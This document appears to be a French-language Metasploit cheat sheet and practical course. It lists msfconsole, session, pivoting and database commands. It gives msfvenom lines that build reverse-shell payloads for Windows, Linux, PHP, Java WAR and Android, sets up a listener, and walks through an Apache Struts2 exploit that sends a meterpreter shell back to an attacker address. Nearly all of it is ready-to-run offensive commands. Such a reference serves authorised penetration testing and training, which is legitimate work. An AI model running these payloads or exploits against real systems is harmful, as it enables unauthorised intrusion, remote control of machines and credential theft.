# METASPLOIT

## résumé

```bash
Toutes les commandes Metasploit (msfconsole, msfvenom, sessions, jobs, db, etc.) avec description détaillée.  
Chaque commande est séparée par deux retours à la ligne pour lecture claire sur GitHub.
```

## détails

```bash
### DÉMARRAGE ET AIDE

msfconsole  
→ Lance la console Metasploit en mode interactif.

msfconsole -q  
→ Lance Metasploit sans bannière ni bruit (quiet mode).

msfconsole -x "COMMANDES; exit"  
→ Exécute une série de commandes puis quitte.

msfconsole -r script.rc  
→ Exécute automatiquement un fichier de commandes RC.

help  
→ Affiche l’aide générale.

help <commande>  
→ Affiche l’aide d’une commande spécifique.

version  
→ Affiche la version de Metasploit.

---

### RECHERCHE ET MODULES

search <terme>  
→ Recherche dans tous les modules avec mot clé.

search type:exploit platform:linux cve:2021  
→ Recherche un exploit Linux lié à un CVE 2021.

use <module>  
→ Charge un module spécifique (exploit, auxiliary, etc.).

show all  
→ Liste toutes les infos du module courant.

show options  
→ Liste les variables obligatoires et optionnelles du module.

show advanced  
→ Liste les options avancées.

show targets  
→ Liste les cibles supportées par le module.

show payloads  
→ Liste les payloads compatibles.

show encoders  
→ Liste les encodeurs disponibles.

show evasion  
→ Liste les modules d’évasion.

show nops  
→ Liste les générateurs de NOP.

info  
→ Affiche les détails du module courant.

info <module>  
→ Affiche les détails d’un autre module sans l’utiliser.

back  
→ Quitte le module sélectionné sans fermer Metasploit.

---

### OPTIONS ET EXÉCUTION

set RHOSTS 10.10.0.0/24  
→ Définit les hôtes cibles du module courant.

setg LHOST 10.10.10.5  
→ Définit l’adresse locale (LHOST) pour tous les modules.

unset RHOSTS  
→ Supprime la variable RHOSTS du module courant.

unsetg LHOST  
→ Supprime une variable globale.

set VERBOSE true  
→ Active la sortie verbeuse.

set Proxies http:127.0.0.1:8080  
→ Définit un proxy HTTP ou HTTPS.

set TARGET 1  
→ Sélectionne la cible numéro 1 du module.

set PAYLOAD windows/x64/meterpreter/reverse_tcp  
→ Définit le payload à utiliser.

check  
→ Vérifie si la cible est vulnérable.

exploit  
→ Lance l’exploit configuré.

exploit -j  
→ Lance l’exploit en job (background).

exploit -z  
→ Ne pas interagir automatiquement avec une session.

exploit -e <encoder>  
→ Lance l’exploit en encodant le payload.

exploit -o KEY=VAL  
→ Redéfinit temporairement une option au lancement.

reload  
→ Recharge le module courant.

---

### JOBS ET SESSIONS

jobs  
→ Liste tous les jobs en arrière-plan.

jobs -K  
→ Tue tous les jobs.

jobs -k <id>  
→ Supprime un job par son ID.

sessions  
→ Liste toutes les sessions ouvertes.

sessions -i <id>  
→ Interagit avec une session active.

sessions -u <id>  
→ Upgrade un shell simple en Meterpreter si possible.

sessions -K  
→ Ferme toutes les sessions.

sessions -C <cmd> -i <id>  
→ Exécute une commande sur une session spécifique.

sessions -n "web01" -i <id>  
→ Renomme une session.

route add <subnet> <mask> <sid>  
→ Ajoute une route via une session (pivot).

route remove <subnet> <mask> <sid>  
→ Supprime une route via une session.

route flush  
→ Supprime toutes les routes.

portfwd add -l <LPORT> -p <RPORT> -r <RHOST>  
→ Redirige un port local vers une machine distante via la session.

portfwd list  
→ Liste les redirections de ports actives.

portfwd delete -l <LPORT> -p <RPORT> -r <RHOST>  
→ Supprime une redirection de port.

---

### BASE DE DONNÉES ET WORKSPACES

db_status  
→ Vérifie l’état de la base de données.

db_connect <user>:<pass>@<host>:<port>/<db>  
→ Connecte Metasploit à une base de données.

db_disconnect  
→ Déconnecte la base de données.

db_nmap -sS -Pn -p- 10.10.0.0/24  
→ Lance un scan Nmap avec import automatique.

workspace  
→ Liste les workspaces existants.

workspace -a pentest  
→ Crée un workspace nommé "pentest".

workspace -r pentest  
→ Supprime le workspace "pentest".

workspace pentest  
→ Passe dans le workspace "pentest".

hosts  
→ Liste les hôtes enregistrés.

hosts -R  
→ Définit RHOSTS avec les hôtes connus.

services  
→ Liste les services détectés sur les hôtes.

vulns  
→ Liste les vulnérabilités connues.

creds  
→ Liste les identifiants enregistrés.

loot  
→ Liste les fichiers collectés.

notes  
→ Liste les notes enregistrées.

db_import scan.xml  
→ Importe des résultats d’outils externes (Nmap, Nessus…).

db_export -f xml out.xml  
→ Exporte la base au format XML.

---

### PAYLOADS AVEC MSFVENOM

msfvenom -l payloads  
→ Liste tous les payloads disponibles.

msfvenom -l encoders  
→ Liste tous les encodeurs.

msfvenom -p <payload> LHOST=<IP> LPORT=<PORT> -f exe -o payload.exe  
→ Génère un exécutable Windows avec payload.

msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=<IP> LPORT=<PORT> -f elf -o payload.elf  
→ Génère un binaire ELF Linux.

msfvenom -p php/meterpreter_reverse_tcp LHOST=<IP> LPORT=<PORT> -f raw -o shell.php  
→ Génère un shell PHP.

msfvenom -p java/jsp_shell_reverse_tcp LHOST=<IP> LPORT=<PORT> -f war -o shell.war  
→ Génère un fichier WAR Java pour déploiement web.

msfvenom -p android/meterpreter/reverse_https LHOST=<IP> LPORT=443 -o payload.apk  
→ Génère une application Android malveillante.

---

### HANDLER

use exploit/multi/handler  
→ Active un listener pour les payloads entrants.

set PAYLOAD windows/x64/meterpreter/reverse_https  
→ Définit le payload à attendre.

set LHOST <IP>  
→ Définit l’adresse locale pour recevoir la connexion.

set LPORT <PORT>  
→ Définit le port local d’écoute.

set ExitOnSession false  
→ Garde le handler actif même après une session.

exploit -j  
→ Lance le handler en arrière-plan.
```

---



# METASPLOIT — COURS PRATIQUE

## résumé

```bash
pratiquer Metasploit sans surcharge théorique.  
Commandes essentielles + usage pratique.
```

## pratique directe

```bash
### 1) LANCER METASPLOIT
msfconsole              # Démarrer
help                    # Aide
search cve:2021         # Rechercher un exploit

### 2) CHARGER UN MODULE
use exploit/multi/http/struts2_content_type_ognl
show options            # Voir les variables
set RHOSTS 10.10.10.5   # Cible
set RPORT 8080          # Port cible
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 10.10.10.1    # IP attaquant
set LPORT 4444          # Port écoute
exploit                 # Lancer

### 3) GÉRER LES SESSIONS
sessions                # Voir les sessions
sessions -i 1           # Interagir avec la session 1
background              # Mettre en arrière-plan
sysinfo                 # Infos système
getuid                  # Utilisateur actuel

### 4) JOBS & ROUTING
jobs -l                 # Lister jobs
sessions -u 1           # Upgrade shell en meterpreter
route add 192.168.1.0 255.255.255.0 1   # Pivot via session 1
portfwd add -l 8080 -p 80 -r 192.168.1.5 # Forward port

### 5) BASE DE DONNÉES
db_status               # Vérifier DB
db_nmap -sS 10.10.0.0/24 # Scan rapide et import
hosts                   # Lister hôtes découverts
services                # Voir services trouvés
creds                   # Identifiants récoltés

### 6) MSFVENOM (PAYLOADS)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.10.1 LPORT=4444 -f exe -o shell.exe
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=10.10.10.1 LPORT=4444 -f elf -o shell.elf
msfvenom -p php/meterpreter_reverse_tcp LHOST=10.10.10.1 LPORT=4444 -f raw -o shell.php

### 7) HANDLER (LISTENER)
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 10.10.10.1
set LPORT 4444
set ExitOnSession false
exploit -j              # Listener en job
```








